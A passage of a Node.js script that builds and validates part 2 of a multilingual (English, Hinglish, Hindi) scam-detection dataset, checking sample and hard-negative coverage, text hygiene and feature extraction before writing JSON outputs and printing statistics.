    assert.ok(trainLangs.has('en') && trainLangs.has('hinglish') && trainLangs.has('hi'), `Scam #${s.scam_id} train split missing language coverage`);
    assert.equal(coveredStages.size, 5, `Scam #${s.scam_id} samples must cover all 5 stages 1..5`);
  }

  assert.ok(hardNegatives.length >= 22, `Need >= 22 hard negatives, got ${hardNegatives.length}`);
  const coveredByHn = new Set();
  const hnLangCounts = { en: 0, hinglish: 0, hi: 0 };
  for (const hn of hardNegatives) {
    assert.ok(VALID_CHANNELS.has(hn.channel), `Invalid HN channel ${hn.channel}`);
    assert.ok(VALID_LANGUAGES.has(hn.language), `Invalid HN language ${hn.language}`);
    assert.ok(VALID_HN_SPLITS.has(hn.split), `Invalid HN split ${hn.split}`);
    assert.ok(!badPlaceholderRe.test(hn.text), `Placeholder in ${hn.hn_id}`);
    assert.ok(!rawUrlRe.test(hn.text), `Raw URL in ${hn.hn_id}`);
    assert.ok(!/₹/.test(hn.text), `Unmasked ₹ in ${hn.hn_id}`);
    assert.equal(hn.normalized_text, normalizeForEmbedding(hn.text));
    assert.deepEqual(hn.extracted_features, extractFeatures(hn.text));
    hn.resembles_scam_ids.forEach((rid) => coveredByHn.add(rid));
    hnLangCounts[hn.language] += 1;
  }
  for (const id of expectedIds) {
    assert.ok(coveredByHn.has(id), `Scam #${id} has no hard negative coverage`);
  }

  // Verify refangForMatching never throws and handles defanged links in Part 2
  assert.ok(refangForMatching('hxxps://test-portal[.]example/path').includes('https://test-portal.example/path'));

  return { totalSamples, splitCounts, langCounts, typeCounts, hnCount: hardNegatives.length, hnLangCounts };
}

function main() {
  const rawPart2 = JSON.parse(fs.readFileSync(SOURCE_PATH, 'utf8'));
  const scams = rawPart2.map(buildCanonicalScam);
  const hardNegatives = buildHardNegatives();
  const stats = validatePart2(scams, hardNegatives);

  fs.mkdirSync(path.dirname(OUT_CANONICAL), { recursive: true });

  const canonicalPayload = {
    metadata: {
      schema_version: '2.0.0',
      part: 2,
      source_file: 'Snoppy Required/scams_20_40.json',
      id_range: { min: 20, max: 40 },
      snp_id_range: { min: 'SNP-020', max: 'SNP-040' },
      total_scams: scams.length,
      total_samples: stats.totalSamples,
      languages_supported: ['en', 'hinglish', 'hi'],
      generated_at: new Date().toISOString()
    },
    scams
  };

  const hardNegativePayload = {
    metadata: {
      schema_version: '2.0.0',
      part: 2,
      id_range: { min: 20, max: 40 },
      total_hard_negatives: hardNegatives.length,
      languages_supported: ['en', 'hinglish', 'hi'],
      generated_at: new Date().toISOString()
    },
    hard_negatives: hardNegatives
  };

  fs.writeFileSync(OUT_CANONICAL, JSON.stringify(canonicalPayload, null, 2) + '\n', 'utf8');
  fs.writeFileSync(OUT_HARD_NEG, JSON.stringify(hardNegativePayload, null, 2) + '\n', 'utf8');

  console.log('Part 2 Canonical Build & Validation PASSED (0 errors)');
  console.log('Scams:', scams.length, '| Total samples:', stats.totalSamples);
  console.log('Sample splits:', stats.splitCounts);
  console.log('Sample languages:', stats.langCounts);
  console.log('Sample source_types:', stats.typeCounts);
  console.log('Hard negatives:', stats.hnCount, '| Languages:', stats.hnLangCounts);
}

main();
